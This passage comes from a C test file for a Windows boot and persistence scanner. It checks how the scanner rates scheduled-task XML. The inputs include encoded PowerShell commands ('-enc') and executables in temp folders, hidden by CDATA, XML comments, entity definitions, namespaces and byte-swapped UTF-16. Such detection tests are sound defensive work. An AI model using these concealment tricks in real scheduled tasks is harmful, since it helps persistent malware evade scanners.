        { EXEC("cmd.exe", "/c &quot;C:\\Program Files\\a.exe&quot; &amp; b.exe &#0; &bogus; &#x;"), SEVERITY_INFO, false },
        { EXEC("<![CDATA[powershell.exe]]>", "-enc AAAA"), SEVERITY_HIGH, false },
        { EXEC("power<!-- x -->shell.exe", "-enc AAAA"), SEVERITY_HIGH, false },
        { "<Task><Exec><!-- <Command>x</Command> --><Command>powershell</Command><Arguments>-enc A</Arguments></Exec></Task>",
          SEVERITY_HIGH, false },
        { "<Task><!-- <Exec><Command>C:\\Temp\\a.exe</Command></Exec> --></Task>", SEVERITY_INFO, false },
        { "<t:Task><t:Exec><t:Command>powershell</t:Command><t:Arguments>-enc A</t:Arguments></t:Exec></t:Task>",
          SEVERITY_HIGH, false },
        { "<t:Task><t:Exec><t:Command>defrag.exe</t:Command></t:Exec></t:Task>", SEVERITY_INFO, false },
        { "<Task><Exec id=\"a>b\"><Command>C:\\Temp\\a.exe</Command></Exec></Task>", SEVERITY_HIGH, false },
        { "<Task><Exec><Command>C:\\ProgramData\\a.exe</Command></Exec><Exec><Command>C:\\Temp\\a.exe</Command></Exec></Task>",
          SEVERITY_HIGH, false },
        { "<!DOCTYPE t [<!ENTITY a \"powershell\">]><Task><Exec><Command>&a;</Command></Exec></Task>", SEVERITY_INFO, true },
        { "<Task><Exec><!-- <Command>C:\\Temp\\a.exe</Command></Exec></Task>", SEVERITY_INFO, true },
    };
    #undef EXEC
    for (size_t i = 0; i < sizeof(docs) / sizeof(docs[0]); i++) {
        const uint8_t *d = (const uint8_t *)docs[i].xml;
        (void)winboot_inspect_task(d, strlen(docs[i].xml), cmd, sizeof(cmd), &sev, &part);
        ASSERT_INT_EQ(sev, docs[i].sev, docs[i].xml);
        ASSERT_INT_EQ(part, docs[i].part, "Only malformed XML is incomplete");
    }

    uint8_t wide[4096];
    for (int bad = 0; bad < 2; bad++)
        for (int bom = 0; bom < 2; bom++) {
            task_xml(bad ? P : "defrag.exe", "-enc AAAA", xml, sizeof(xml));
            size_t n = utf16le(xml, bom == 1, wide, sizeof(wide));
            for (size_t i = 0; i < n; i += 2) {  // big-endian, as schtasks also accepts
                uint8_t x = wide[i];
                wide[i] = wide[i + 1];
                wide[i + 1] = x;
            }
            ASSERT_TRUE((winboot_inspect_task_xml(wide, n, NULL, 0) != NULL) == (bad == 1), "UTF-16BE task read");
        }
    TEST_PASS("test_task_actions");
}

int main(void) {
    printf("\n--- Running Windows Boot Engine Tests ---\n");
    if (!mkdtemp(g_root)) {
        perror("mkdtemp");
        return 1;
    }
    test_windows_root();
    test_scan();
    test_oversized_driver();
    test_core_unverified();
    test_orchestrator();
    test_measured_boot();
    test_boot_start();
    test_bcd();
    test_evtx();
    test_persistence();
    test_winlogon_entries();
    test_ifeo_sample();
    test_ifeo_filter();
    test_suspect_command();
    test_long_run_name();
    test_long_values();
    test_not_checked();
    test_no_drivers_dir();
    test_ransomware();
    test_catalog();
    test_sched_tasks();
    test_task_actions();
    char cmd[128];
    snprintf(cmd, sizeof(cmd), "rm -rf '%s'", g_root);
    if (system(cmd) != 0) fprintf(stderr, "warning: cleanup of %s failed\n", g_root);
    TEST_SUMMARY();
    return 0;
}
